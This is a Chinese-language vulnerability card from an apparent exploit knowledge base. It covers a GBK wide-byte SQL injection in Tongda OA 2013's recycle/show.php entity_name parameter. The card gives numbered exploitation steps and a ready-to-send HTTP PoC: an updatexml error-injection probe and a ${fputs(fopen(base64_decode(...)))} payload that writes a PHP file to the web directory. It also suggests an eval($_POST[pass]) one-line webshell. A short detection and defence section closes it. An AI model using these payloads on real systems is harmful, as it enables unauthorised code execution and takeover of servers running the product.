---
id: web-generic-sqli-tongda-oa-2013-entity-name-gbk-injection-php-write
title: 通达OA 2013 recycle/show.php entity_name 宽字节注入：PHP 字符串插值执行 fputs 直接写出 WebShell
type: scenario
domain: web
path: web/generic/sqli
technique: tongda-oa-gbk-injection-php-interpolation-webshell
tags:
- web
- sqli
- gbk
- wide-byte
- tongda-oa
- php
- string-interpolation
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V877
  verified_at: '2026-11-16T22:56:59+08:00'
  notes: '已对照原文与 8 张图核对：show.php 第 18 行 $ENTITY=$_GET[''entity_name'']（图 02）、entity_name=1 报错显示拼进 SQL（图 03）、%da'' updatexml 报错回显 ~root@127.0.0.1~（图 04）、%d5'' ${fputs(fopen(base64_decode(YXY4ZC5waHA),w),base64_decode(PD9waHAKCWVjaG8gZGF0ZSgnWS1tLWQgaDppOnMnLCB0aW1lKCkpOw))} # 触发 SQL 报错（图 05/06）、av8d.php 落地输出时间（图 07）、目录中 av8d.php 1KB（图 08），宽字节细节（%d5/%da 与 0x5c 组成 GBK 字）与 payload 均一致；base64 实测解码为 av8d.php 与 <?php echo date(''Y-m-d h:i:s'', time());?>，正确。原文未给出 ${...} 被 PHP 求值的完整调用链，卡片改为“某处求值、可能为查询条件/错误处理路径”的保守表述（medium 合理）。dedup 候选（ugo.php 双重编码注入、2015 retrieve_pwd 盲注、2017 keywords）均为同产品不同注入点，非同链。原文未给受影响区间（仅 TDOA2013 环境），不设 affected_versions。未验证点：未复现，求值 sink 未定位。'
url: /docs/web/generic/sqli/web-generic-sqli-tongda-oa-2013-entity-name-gbk-injection-php-write/
draft: false
kb_aliases:
- 通达OA 宽字节注入 getshell
- entity_name 宽字节注入
- TDOA2013 注入写马
- ${} 变量变量插值写 shell
---

## 一句话结论

通达OA 2013 的 `/general/crm/studio/modules/recycle/show.php` 把 GET 参数 `entity_name` 直接拼进 SQL，且数据库连接为 GBK 编码，`%d5'`/`%da'` 宽字节可闭合引号注入；确认注入后，用 `${ fputs(fopen(base64_decode(...),w),base64_decode(...))}` 形式的 PHP 表达式作为注入内容，会在通达OA 处理 SQL 语句的 PHP 字符串上下文中被求值，直接在当前模块目录写出 WebShell。

## 原理

- `show.php` 中 `$ENTITY = $_GET['entity_name'];`，该值一路传入 `getModuleQuickLinkStr($ENTITY)` 及 `entity_name = '$ENTITY'` 形式的视图 SQL，多处直接字符串拼接，没有参数化查询。
- 数据库连接字符集是 GBK：`addslashes`/转义会在 `'` 前补 `0x5c`，而 `%d5`、`%da` 等首字节与 `0x5c` 恰好组成一个合法 GBK 汉字，转义反斜杠被“吃掉”，后面的 `'` 逃逸出字符串，实现宽字节注入。
- 错误页会回显完整 SQL 与 MySQL 报错（`错误#1064` / `错误#1105`），可用 `and updatexml(1,concat(0x7e,user(),0x7e),1)` 回显当前数据库用户来确认注入成立。
- getshell 的关键：注入内容中的 `${ expr }` 是 PHP 双引号字符串的变量变量插值语法——`${ fputs(...) }` 会先执行表达式再把结果当变量名。原文未给出完整调用链；从其结果（文件落地）与「base64 不能含 `=`」的约束反推，通达OA 某处会把含注入文本的查询字符串/SQL 放进会被 PHP 求值的字符串上下文（可能为查询条件解析或错误处理等路径），于是 `fputs(fopen(base64_decode('文件名'),'w'), base64_decode('PHP代码'))` 被执行，在当前工作目录（即该模块目录）落地 PHP 文件。
- 文章明确提示：base64 编码后的 payload 中不能包含 `=`，否则无法写入 shell——因为 payload 进入 SQL/字符串处理后 `=` 会破坏构造，构造 base64 时应去掉填充符或选择无填充的编码结果。
- 最终效果：访问 `/general/crm/studio/modules/recycle/<文件名>.php`，写入的 PHP 被执行（文章写入的是输出当前时间的探针），WebShell 路径可确定。

## 触发条件

- 目标为通达OA 2013 等老版本，`show.php` 的 `entity_name` 可控且直接拼入 SQL；
- 数据库连接/页面字符集为 GBK，存在宽字节转义缺陷；
- 错误回显开启（报错语句可读到完整 SQL，便于验证注入）；
- 应用对 SQL 语句的处理会把注入文本放进可被 PHP 求值的字符串上下文（该产品/版本特性）；
- 模块目录可写且位于 Web 可访问路径、允许 PHP 解析。

## 利用步骤

1. 访问 `/general/crm/studio/modules/recycle/show.php?entity_name=1`，观察页面回显的 SQL 语句与报错，确认参数被拼进 `entity_name = '...'`。
2. 宽字节报错注入验证：`/general/crm/studio/modules/recycle/show.php?entity_name=1%da' and updatexml(1,concat(0x7e,user(),0x7e),1)--+`，页面出现 `~root@...~` 即注入成立。
3. 准备 WebShell 内容并 base64 编码（去掉 `=`），例如内容 `<?php eval($_POST[pass]);?>`，得到内容 b64；再对文件名 `av8d.php` 做 base64 得文件名 b64。
4. 构造注入：`entity_name=1%d5' ${ fputs(fopen(base64_decode(<文件名b64>),w),base64_decode(<内容b64>))} #`，整体 URL 编码后发送。
5. 访问 `/general/crm/studio/modules/recycle/av8d.php` 验证（探针会输出时间）；换成一句话后即可连接管理。
6. 若报错路径不可用或 payload 含 `=`，调整 base64（去填充）或换用文件包含路线（见关联卡）。

## PoC

```http
# 1) 报错注入验证
GET /general/crm/studio/modules/recycle/show.php?entity_name=1%da'%20and%20updatexml(1,concat(0x7e,user(),0x7e),1)--+ HTTP/1.1
Host: target

# 2) 写 WebShell（文件名 av8d.php，内容为 <?php echo date('Y-m-d h:i:s', time());）
GET /general/crm/studio/modules/recycle/show.php?entity_name=1%d5'%20${%20fputs(fopen(base64_decode(YXY4ZC5waHA),w),base64_decode(PD9waHAKCWVjaG8gZGF0ZSgnWS1tLWQgaDppOnMnLCB0aW1lKCkpOw))}%20%23 HTTP/1.1
Host: target

# 3) 访问验证
GET /general/crm/studio/modules/recycle/av8d.php HTTP/1.1
Host: target
```

## 变体与关联

- 关联：[[web-generic-sqli-gbk-wide-byte-escape-bypass]]（宽字节转义吃反斜杠的原理）；[[web-generic-sqli-tongda-oa-2013-ugo-oa-user-double-urlencode-error-injection]]（同产品 2013 另一注入点，双重 URL 编码报错注入）；[[web-php-file-inclusion-tongda-oa-any-user-login-lfi-getshell]]、[[web-php-file-inclusion-tongda-oa-113-uid-login-im-upload-gateway-lfi]]（通达OA 文件包含 getshell 路线）。
- 变体：首字节可用 `%d5`/`%da`/`%df` 等；`${ ... }` 内可换成任意 PHP 表达式（如直接 `file_put_contents`）；无错误回显时可盲注，但无法借回显/日志落地此写法。
- 边界：连接为 UTF-8、参数化查询、模块目录不可写或禁止 PHP 解析时该方法不成立。

## 检测与防御

- 防御：所有 SQL 使用参数化查询/预编译；数据库连接与页面统一 UTF-8，避免宽字节；关闭错误回显（display_errors）与详细 SQL 报错页。
- 防御：Web 模块目录/上传目录禁止 PHP 执行，目录权限最小化；对 `entity_name` 等参数做类型白名单。
- 检测：请求中出现 `%d5'`/`%da'`、`updatexml`、`${`、`fputs(fopen(base64_decode` 等特征；模块目录新增 PHP 文件与被访问记录；Web 目录写入告警。
